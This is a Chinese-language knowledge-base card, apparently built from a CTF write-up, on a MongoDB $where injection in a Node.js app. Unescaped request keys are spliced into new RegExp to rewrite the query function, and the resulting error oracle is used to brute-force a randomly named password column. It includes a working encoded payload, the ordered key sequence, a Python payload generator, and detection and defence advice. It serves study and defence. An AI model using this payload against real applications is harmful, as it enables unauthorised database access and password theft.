---
id: web-nodejs-mongodb-regexp-key-injection-where-error-oracle
title: Node.js + MongoDB $where 模板替换注入：用户可控键名未转义拼入 new RegExp 造成正则注入，按参数顺序把函数改写为字符串比较，借 ReferenceError 回显逐位爆破随机列名口令
type: scenario
domain: web
path: web/nodejs
technique: mongodb-where-regex-key-template-replacement-injection-oracle
tags:
- nodejs
- mongodb
- nosql
- where
- regex-injection
- blind-injection
- error-based
- oracle
- javascript
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1462
  verified_at: '2026-12-21T07:46:22+08:00'
  notes: 已对照原文全文与3张图核对：check_function 模板、键名进入 new RegExp 正则、值过滤与 JSON.stringify 替换、?|1 正则逐条改写为字符串比较、ReferenceError 布尔 oracle 与 payload 均与原文一致；已修正错误分支表述（原题源码为 if(e) throw e;，复现代码为 res.end(e.stack)）并补充错误回显前提；已确认无赛事/题名/作者名入卡。未验证点：未实际复跑。
url: /docs/web/nodejs/web-nodejs-mongodb-regexp-key-injection-where-error-oracle/
draft: false
kb_aliases:
- MongoDB $where 正则注入
- new RegExp 键名注入
- 占位符 replace 模板注入
- RegExp 未转义 用户输入
- $where 报错盲注
- ReferenceError 布尔 oracle
- MongoDB 比较盲注 逐位爆破
- 随机列名 无列名注入
---

## 一句话结论

Node.js（Express + MongoDB）应用把 `req.body` 每个字段的「键名」直接拼进 `new RegExp('#'+k+'#','gm')` 去替换 `$where` 模板函数里的 `#k#` 占位符（替换内容是 `JSON.stringify(值)`），而代码只对「值」过滤 `# ( )`、对键名不做正则转义。攻击者用可控键名做正则注入：`?` 让左侧 `#` 可选失效、`|1` 让右侧 `#` 失效，再按请求参数的提交顺序，让每条参数的「键名=正则、值=字符串字面量」依次把 `$where` 的 check_function 改写成 `"<猜测>"<=this["password_<随机列名>"] +""`；比较成立则 `return 1`、updateOne 命中、响应 `ok`，不成立则 `return ""+a+""` 抛 `ReferenceError: a is not defined` 且错误栈被回显给客户端（文章复现代码为 `res.end(e.stack)`）——形成报错布尔 oracle，按字典序逐位即可爆破出 32 位 hex 口令（列名随机也不构成障碍）。

## 原理

- **`$where` 的服务端 JS**：应用把 `{"$where": check_function}` 作为 updateOne 的查询条件——只有该 JS 函数返回真，`$set` 才会执行。
- **模板与替换逻辑**：check_function 形如

  ```js
  'if(this.username == #username# && #username# == "admin" && hex_md5(#password#) == this.'+password_column+'){\nreturn 1;\n}else{\nreturn 0;}'
  ```

  其中 `password_column = "password_"+Math.random().toString(36).slice(2)`（每人不同的随机列名），口令写入该列。随后：

  ```js
  for(var k in req.body){
      var valid = ['#','(',')'].every((x)=>{return req.body[k].indexOf(x) == -1});
      if(!valid) { res.send('Nope'); return next(); }
      check_function = check_function.replace(new RegExp('#'+k+'#','gm'), JSON.stringify(req.body[k]))
  }
  ```

  ——键名 `k` 未转义直接进 RegExp 源码；值经 `JSON.stringify` 变成带双引号的 JS 字符串字面量；只检查「值」是否含 `#`、`(`、`)`，键名不受检查。
- **正则注入三件套 `?<正则>|1`**：拼出的正则是 `#?<正则>|1#`——`#?` 让占位符左侧的 `#` 可选（等效删掉定界符），`<正则>` 是攻击者要命中的模板片段，`|1#` 分支让右侧 `#` 不再约束匹配。于是任意一条 body 参数都能对 check_function 的任意位置做一次 replace（`gm` 全局多行）。
- **顺序即脚本**：Node.js 中 `for...in req.body` 的遍历顺序就是请求参数提交顺序；每条替换基于上一条的结果，所以多条「恶意键名 + 字符串字面量值」能像拼装脚本一样把函数改成想要的形态（键被重排则前一步的铺垫失效）。
- **改写序列（文章最终结果）**：

  ```js
  if(this.username == "admin" && "admin" == "admin" && "123"<=this["password_<随机列名>"] +""){
  return 1;
  }else{
  return ""+a+""}
  ```

  - `?(?=\){)|1` → `] +`：命中 `){`，让 `this.password_<列名>` 后多出字符串 `"] +"`，为 `this["<列名>"]` 闭合铺垫；
  - `?== this.|1` → `<=this[`：把 `== this.` 改成 `<=this[`，造出比较符 `<=` 并打开 `this[`；
  - `?hex.*?rd.*?"|1` → 猜测值（如 `1`/`9`）：匹配从 `hex` 到（`#password#` 里的 `rd` 之后）第一个 `"` 的整段，把 `hex_md5(#password#) ...` 替换成字符串 `"<猜测>"`；
  - `?"(?=\))|1` → 空串：匹配 `)` 前的 `"`，替换成空串字面量 `""`，闭合引号得到 `+""){`；
  - `?0;|1` → 标记串：把 `return 0;` 变成 `return "<标记>"}`；
  - `?<标记>|1` → `+a+`：把标记串替换成 `+a+`，得到 `return ""+a+""}`（引用未定义变量 a）。
- **oracle 的两种回显**：`"<猜测>" <= this["<列名>"] + ""` 在 JS 里是字符串字典序比较——成立 → `return 1` → updateOne 命中 → `$set last_access` → 响应 `ok`；不成立 → `return ""+a+""` → JS `ReferenceError: a is not defined` → MongoDB 驱动抛 MongoError → 错误被回显给客户端（文章复现代码在错误回调里 try/catch + `res.end(e.stack)`；原题源码片段为 `if(e) throw e;`，但线上探测确实返回了完整 MongoError 堆栈；文章实测 `MongoError: ReferenceError: a is not defined ... near '""}' (line 4)`）。
- **为什么值过滤挡不住**：需要的 `(?=...)`、`\`、`"`、`|` 全在「键名」里（不受值检查约束）；值只是普通字符串（`] +`、`<=this[`、`1`、空串、`+a+`），不含 `#()`，能通过校验。
- **随机列名不是障碍**：模板里本来就有 `this.<列名>`，用 `== this.`→`<=this[` 与 `){`→`] +` 两条替换把它改成 `this["<列名>"]` 的方括号访问，无需知道列名。
- **前置条件**：模板里 `#username# == "admin"` 要求传入的 username 必须为 admin（且 `this.username` 也等于 admin），因此先要知道/猜中一个已存在的用户名。

## 触发条件

- Node.js（Express + body-parser urlencoded）应用用用户可控键名拼 `new RegExp('#'+k+'#','gm')` 做模板替换来构造 `$where` JS 字符串，并交给 MongoDB 查询/更新执行。
- 只校验字段值（如只禁 `#`、`(`、`)`）而不校验键名；对键名未做正则转义。
- 目标 MongoDB 允许 `$where` 执行服务端 JS（旧版本默认开启或未禁用）。
- 服务端把数据库/JS 执行错误回显给客户端（文章复现代码为 `res.end(e.stack)`；线上目标的报错响应直接带 MongoError 堆栈）——报错 oracle 成立的前提。
- 提交方能把参数放在 urlencoded body 里并保持键的提交顺序（文章用 Burp 直接发包；会自动重排键的客户端如 Python dict 会导致序列失败）。
- 已知一个存在的用户名（模板要求 `username == "admin"`）。

## 利用步骤

1. 读源码：定位 `check_function` 模板、`replace(new RegExp('#'+k+'#','gm'), JSON.stringify(req.body[k]))`、值过滤 `['#','(',')']`、以及错误处理是否把错误栈回显给客户端（原题源码片段为 `if(e) throw e;`，文章复现代码为 try/catch + `res.end(e.stack)`）。
2. 探报错面：提交 `username[]=admin&password=2` 之类让值变成数组，观察响应里是否出现 `MongoError: exception: SyntaxError: Unexpected token ILLEGAL`（错误栈回显）。
3. 设计键名正则序列（按顺序，每条针对上一步结果）：`?(?=\){)|1`→`] +`；`?== this.|1`→`<=this[`；`?hex.*?rd.*?"|1`→猜测值；`?"(?=\))|1`→空串；`?0;|1`→标记串；`?<标记>|1`→`+a+`。
4. 用脚本把键名/值分别 URL 编码（`urllib.quote`），按上述顺序拼进 body；注意客户端不得重排键（文章最终用 Burp 手工按顺序提交）。
5. 发送后判读：响应 `ok` = 猜测 ≤ 口令（字典序）；响应包含 `ReferenceError: a is not defined` = 猜测 > 口令。
6. 逐位/二分爆破 32 位 hex 口令：文章先猜 `9`（报错，说明首位更小）再猜 `1`（ok），之后按字典序逐位求出整串（文章最终得到与初始化一致的 32 位 hex 值）。

## PoC

解密前的 payload（键名/值已 URL 编码，标记串用 `marker` 表示）：

```text
username=admin&%3F%28%3F%3D%5C%29%7B%29%7C1=%5D%20%2B&%3F%3D%3D%20this.%7C1=%3C%3Dthis%5B&%3Fhex.%2A%3Frd.%2A%3F%22%7C1=9&%3F%22%28%3F%3D%5C%29%29%7C1=&%3F0%3B%7C1=marker&%3Fmarker%7C1=%2Ba%2B
```

解码后的 req.body（顺序即替换顺序，不能乱）：

```text
username            = admin
?(?=\){)|1          = ] +
?== this.|1         = <=this[
?hex.*?rd.*?"|1     = 9            # 猜测值，换成 1 等继续试
?"(?=\))|1          = (空)
?0;|1               = marker
?marker|1           = +a+
```

最终被改写成的 check_function：

```js
if(this.username == "admin" && "admin" == "admin" && "9"<=this["password_<随机列名>"] +""){
return 1;
}else{
return ""+a+""}
```

响应差异（oracle）：

```text
猜测 9（大于口令首位 2）→ MongoError: ReferenceError: a is not defined ... near '""}' (line 4)
猜测 1（小于等于口令首位 2）→ ok
```

原文的 payload 生成脚本（`urllib.quote` 逐对编码）：

```python
import urllib
payload = ""
string = 'username:admin,?(?=\\){)|1:] +,?== this.|1:<=this[,?hex.*?rd.*?"|1:9,?"(?=\\))|1:,?0;|1:marker,?marker|1:+a+'
num = string.split(",")
for i in num:
    tmp = i.split(":")
    payload += urllib.quote(tmp[0])+"="+urllib.quote(tmp[1])+"&"
    print(payload[:-1])
```

（原文因 Python dict 提交时会按键名重排、破坏替换顺序，最后改用 Burp 按上表顺序原始提交。）

## 变体与关联

- [[web-generic-sqli-mongodb-where-javascript-injection]]：`$where` JS 注入的「输入直接拼进 JS 函数 + `;return true` 闭合」变体；本卡输入不直接进 JS 模板，而是先进 RegExp 源码，借模板 replace 依次改写已有 JS。
- 同源手法（用户输入拼进 `new RegExp` 未转义）可推广到其它模板替换、黑名单过滤、路由匹配场景：让原定匹配目标失效（`?`）或替换匹配对象；本卡的 `?<正则>|1` 就是消掉 `#` 定界符的具体构造。
- 报错布尔 oracle 思路与 MongoDB 报错注入一致：把 `e.stack`/`e.message` 回显当位；假分支用 `ReferenceError` 构造，无需时间盲注。
- Node.js 中 urlencoded 对象键顺序 = 提交顺序（不同于 PHP 数组参数的部分实现），是「多步替换按序生效」能成立的前提。
- 相关 Node.js + MongoDB 注入卡：[[web-nodejs-mongodb-json-operator-injection-prefix-oracle]]、[[web-nodejs-mongodb-objectid-ducktype-operator-error-eval-rce]]（同主题不同注入层）。

## 检测与防御

- 防御：不要把用户输入（尤其键名）拼进 `new RegExp`——用转义函数或固定占位符白名单（只允许 `username`/`password` 这类预期键）；避免 `$where`，改用参数化查询操作符。
- 对 req.body 的键名与值都做白名单校验（键名只收预期字段名）；过滤正则元字符与 `#`。
- 不向客户端返回 `e.stack`/`e.message`（统一错误页 + 服务端日志）。
- 检测：请求键名含 `( ? | \ * "` 等正则元字符或大量 `%3F%28...` 编码；`$where` 报错中包含 `ReferenceError`/未定义变量；同一接口高频仅 `ok`/报错的二态响应。
- 加固 MongoDB：关闭服务端 JS（禁用 `$where`/`javascriptEnabled`）。
